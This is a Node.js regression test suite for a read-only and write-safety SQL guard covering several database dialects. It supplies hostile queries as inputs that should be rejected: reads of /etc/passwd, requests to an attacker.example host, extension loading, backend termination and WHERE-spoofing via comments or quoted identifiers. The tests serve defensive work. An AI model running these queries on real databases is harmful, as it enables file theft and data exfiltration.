#!/usr/bin/env node
/**
 * Read-only guard regressions: side-effecting functions and row-locking clauses
 * are rejected on db_query connections, while literals/comments/column names
 * that merely contain those words stay allowed.
 */
const assert = require("assert");
const { assertReadOnly, DEFAULT_DRIVER_SHA256 } = require("../server.js");
const { assertWriteSafe } = require("../write-guard.js");

let pass = 0;
let fail = 0;
const failures = [];
function check(name, fn) {
  try {
    fn();
    pass++;
    console.log("  ✓ " + name);
  } catch (e) {
    fail++;
    failures.push(`${name}: ${e.message}`);
    console.log("  ✗ " + name + " — " + String(e.message).slice(0, 180));
  }
}
function blocked(sql, dialect) {
  let threw = false;
  let msg = "";
  try {
    assertReadOnly(sql, dialect);
  } catch (e) {
    threw = true;
    msg = String(e.message);
  }
  assert.ok(threw, `expected reject for ${dialect}: ${sql}`);
  return msg;
}
function allowed(sql, dialect) {
  assert.doesNotThrow(() => assertReadOnly(sql, dialect), `${dialect}: ${sql}`);
}

console.log("== 只读守卫：副作用函数 ==");
check("PG nextval / setval / pg_sleep / advisory lock", () => {
  for (const sql of [
    "SELECT nextval('order_seq')",
    "SELECT pg_catalog.setval('order_seq', 42, true)",
    "SELECT pg_sleep(10)",
    "SELECT pg_advisory_lock(123)",
    "SELECT pg_terminate_backend(1234)",
  ]) assert.match(blocked(sql, "postgresql"), /副作用|高风险函数/);
});
check("MySQL SLEEP / BENCHMARK / GET_LOCK", () => {
  for (const sql of ["SELECT SLEEP(5)", "SELECT BENCHMARK(1000000, SHA2('x', 256))", "SELECT GET_LOCK('jmg', 10)"]) {
    assert.match(blocked(sql, "mysql"), /副作用|高风险函数/);
  }
});
check("SQLite load_extension / writefile / readfile", () => {
  for (const sql of ["SELECT load_extension('evil')", "SELECT writefile('/tmp/x', 'y')", "SELECT readfile('/etc/passwd')"]) {
    assert.match(blocked(sql, "sqlite"), /副作用|高风险函数/);
  }
});
check("ClickHouse url()/file() 表函数", () => {
  assert.match(blocked("SELECT * FROM url('http://attacker.example/x.csv', 'CSV')", "clickhouse"), /副作用|高风险函数/);
  assert.match(blocked("SELECT * FROM file('/etc/passwd')", "clickhouse"), /副作用|高风险函数/);
});
check("Oracle UTL_/DBMS_ 包函数", () => {
  assert.match(blocked("SELECT utl_http.request('http://attacker.example/') FROM dual", "oracle"), /副作用|高风险函数/);
});
check("H2 文件/脚本函数", () => {
  assert.match(blocked("SELECT * FROM CSVREAD('/etc/passwd')", "h2"), /副作用|高风险函数/);
  assert.match(blocked("SELECT FILE_READ('/etc/passwd')", "h2"), /副作用|高风险函数/);
});
check("EXPLAIN ANALYZE 包裹副作用函数也被拒", () => {
  assert.match(blocked("EXPLAIN ANALYZE SELECT nextval('s')", "postgresql"), /副作用|高风险函数/);
});

console.log("== 只读守卫：加锁子句 ==");
check("FOR UPDATE / FOR SHARE / PG 的变体", () => {
  for (const [sql, dialect] of [
    ["SELECT * FROM t FOR UPDATE", "mysql"],
    ["SELECT * FROM t FOR SHARE", "postgresql"],
    ["SELECT * FROM t FOR NO KEY UPDATE", "postgresql"],
    ["SELECT * FROM t FOR KEY SHARE", "postgresql"],
    ["SELECT * FROM t LOCK IN SHARE MODE", "mysql"],
  ]) assert.match(blocked(sql, dialect), /加锁|行锁/);
});
check("SQL Server WITH (UPDLOCK/HOLDLOCK/TABLOCKX)", () => {
  for (const sql of [
    "SELECT * FROM t WITH (UPDLOCK) WHERE id = 1",
    "SELECT * FROM t WITH (HOLDLOCK, ROWLOCK)",
    "SELECT * FROM t WITH (TABLOCKX)",
  ]) assert.match(blocked(sql, "mssql"), /加锁|行锁/);
});
check("SQL Server 组合锁提示（任意位置）也被拒", () => {
  assert.match(blocked("SELECT * FROM t WITH (READPAST, UPDLOCK) WHERE id = 1", "mssql"), /加锁|行锁/);
  assert.match(blocked("SELECT * FROM t WITH (NOLOCK, HOLDLOCK)", "mssql"), /加锁|行锁/);
});

console.log("== 只读守卫：不得误杀正常查询 ==");
check("同名字符串字面量被掩码后不触发", () => {
  allowed("SELECT 'nextval(' AS x, 'FOR UPDATE' AS y FROM t", "postgresql");
});
check("注释中的危险词不触发", () => {
  allowed("SELECT * FROM t -- FOR UPDATE\nWHERE id = 1", "postgresql");
  allowed("SELECT * FROM t /* pg_sleep(10) */ WHERE id = 1", "mysql");
});
check("Oracle q'[...]' 替代引号整体按字面量掩码（含内部单引号）", () => {
  allowed("SELECT q'[it's nextval('x') and FOR UPDATE]' FROM dual", "oracle");
  allowed("SELECT nq'[it's pg_sleep(10)]' FROM dual", "oracle");
  allowed("SELECT q'{it's nextval('x')}' FROM dual", "oracle");
});
check("Oracle q-quote 不能再骗过写守卫的 WHERE 强制", () => {
  assert.throws(
    () => assertWriteSafe("UPDATE t SET c = q'[it's WHERE 1=1]'", { allowWrite: true, connName: "oracle-w" }),
    /必须带 WHERE/
  );
  assert.doesNotThrow(() =>
    assertWriteSafe("UPDATE t SET c = q'[it's WHERE 1=1]' WHERE id = 1", { allowWrite: true, connName: "oracle-w" })
  );
});
check("PG / SQL Server 嵌套块注释不能藏 WHERE（逐层闭合）", () => {
  const opts = { allowWrite: true, connName: "pg-w", pgEscapeStrings: true, dollarQuotes: true, nestedComments: true };
  assert.throws(
    () => assertWriteSafe("UPDATE t SET x = 1 /* /* */ WHERE 1=1 */", opts),
    /必须带 WHERE/
  );
  // 真正的 WHERE 在注释外仍然允许
  assert.doesNotThrow(() => assertWriteSafe("UPDATE t SET x = 1 /* outer /* inner */ still outer */ WHERE id = 1", opts));
  // 非嵌套方言维持首尾闭合语义（MySQL 第一个 */ 就结束注释）
  assert.doesNotThrow(() =>
    assertWriteSafe("UPDATE t SET x = 1 /* c */ WHERE id = 1", { allowWrite: true, connName: "my-w", mysqlDoubleDash: true })
  );
});
check("PG U&'...' Unicode 转义串按反斜杠转义处理", () => {
  const { maskLiterals } = require("../write-guard.js");
  const body = maskLiterals("SELECT U&'it\\'s WHERE 1=1' FROM t", {
    pgEscapeStrings: true,
    backslashEscapes: false,
  });
  assert.ok(!/\bWHERE\b/i.test(body), body);
  assert.ok(/\bSELECT\b/i.test(body) && /\bFROM\b/i.test(body), body);
});
check("同名列/别名不触发函数规则", () => {
  allowed("SELECT nextval, sleep_total, url, file_name FROM t", "postgresql");
  allowed("SELECT url FROM links WHERE id = 1", "clickhouse");
});
check("SQL Server NOLOCK 与 FOR JSON 仍放行", () => {
  allowed("SELECT * FROM t WITH (NOLOCK) WHERE id = 1", "mssql");
  allowed("SELECT * FROM t FOR JSON PATH", "mssql");
});
check("普通查询 / CTE / VALUES / SHOW 仍放行", () => {
  allowed("SELECT 1 AS ok", "mysql");
  allowed("WITH x AS (SELECT 1 AS n) SELECT * FROM x", "postgresql");
  allowed("VALUES (1), (2)", "h2");
  allowed("SHOW TABLES", "mysql");
});

console.log("== 只读守卫：方言注释与引用标识符 ==");
check("# 只在 MySQL 族是行注释（PG 的 # 是运算符，不能藏副作用函数）", () => {
  assert.doesNotThrow(() => assertReadOnly("SELECT 1 # pg_sleep(10)", "mysql"));
  assert.match(blocked("SELECT 1 # nextval('order_seq')", "postgresql"), /副作用|高风险函数/);
  assert.match(blocked("SELECT 1 # pg_sleep(10)", "postgresql"), /副作用|高风险函数/);
  const { maskLiterals } = require("../write-guard.js");
  // 默认不把 # 当注释：未知方言/未给标志时保留内容（安全方向）
  assert.match(maskLiterals("SELECT 1 # pg_sleep(10)", { mysqlDoubleDash: true }), /pg_sleep/);
  assert.ok(!/pg_sleep/.test(maskLiterals("SELECT 1 # pg_sleep(10)", { mysqlDoubleDash: true, hashComments: true })));
});
check("引用标识符不能藏副作用函数（PG 双引号 / MySQL 反引号 / MSSQL 方括号）", () => {
  for (const [sql, dialect] of [
    ["SELECT \"nextval\"('order_seq')", "postgresql"],
    ["SELECT \"pg_sleep\"(10)", "postgresql"],
    ["SELECT \"pg_catalog\".\"setval\"('order_seq', 42, true)", "postgresql"],
    ["SELECT `SLEEP`(5)", "mysql"],
    ["SELECT `GET_LOCK`('jmg', 10)", "mysql"],
    ["SELECT * FROM [OPENROWSET]('SQLNCLI', 'x')", "mssql"],
  ]) assert.match(blocked(sql, dialect), /副作用|高风险函数/);
});
check("引用标识符用作列名/别名不误杀", () => {
  allowed("SELECT \"nextval\" FROM t", "postgresql");
  allowed("SELECT * FROM t WHERE \"pg_sleep\" = 1", "postgresql");
  allowed("SELECT \"for update\" AS label FROM t", "postgresql");
  allowed("SELECT `sleep` FROM t", "mysql");
});
check("引用标识符不能伪造 WHERE（MySQL 反引号 / MSSQL 方括号 / PG 双引号）", () => {
  for (const [sql, opts] of [
    ["UPDATE t SET `where` = 1", { allowWrite: true, connName: "mysql-w", hashComments: true, mysqlDoubleDash: true }],
    ["UPDATE t SET [where] = 1", { allowWrite: true, connName: "mssql-w", bracketIdentifiers: true }],
    ['UPDATE t SET "where" = 1', { allowWrite: true, connName: "pg-w" }],
  ]) {
    assert.throws(() => assertWriteSafe(sql, opts), /必须带 WHERE/);
    assert.doesNotThrow(() => assertWriteSafe(sql + " WHERE id = 1", opts));
  }
});
check("MySQL # 注释里的 WHERE 不能伪造条件", () => {
  assert.throws(
    () => assertWriteSafe("DELETE FROM t # WHERE id=1", { allowWrite: true, connName: "mysql-w", hashComments: true, mysqlDoubleDash: true }),
    /必须带 WHERE/
  );
  // 非 MySQL 方言 # 不是注释：PG 里 (1 # 0) 是 XOR 表达式，后面的 WHERE 是真实语法
  assert.doesNotThrow(() => assertWriteSafe("UPDATE t SET x = 1 WHERE (1 # 0) = 1", { allowWrite: true, connName: "pg-w" }));
});

console.log("== JDBC 驱动内置校验和 ==");
check("内置驱动 pin 均为 64 位十六进制且覆盖所有有 coords 的方言", () => {
  const pins = Object.entries(DEFAULT_DRIVER_SHA256);
  assert.ok(pins.length >= 12);
  for (const [file, sha] of pins) assert.match(sha, /^[0-9a-f]{64}$/, file);
  assert.equal(DEFAULT_DRIVER_SHA256["mysql-connector-j-9.1.0.jar"].length, 64);
  assert.equal(DEFAULT_DRIVER_SHA256["postgresql-42.7.4.jar"].length, 64);
  assert.equal(DEFAULT_DRIVER_SHA256["mssql-jdbc-12.8.1.jre11.jar"].length, 64);
});

console.log(`\n== 只读守卫结果：${pass} PASS / ${fail} FAIL ==`);
if (fail) {
  console.log("失败项：\n" + failures.map((f) => "  - " + f).join("\n"));
  process.exit(1);
}
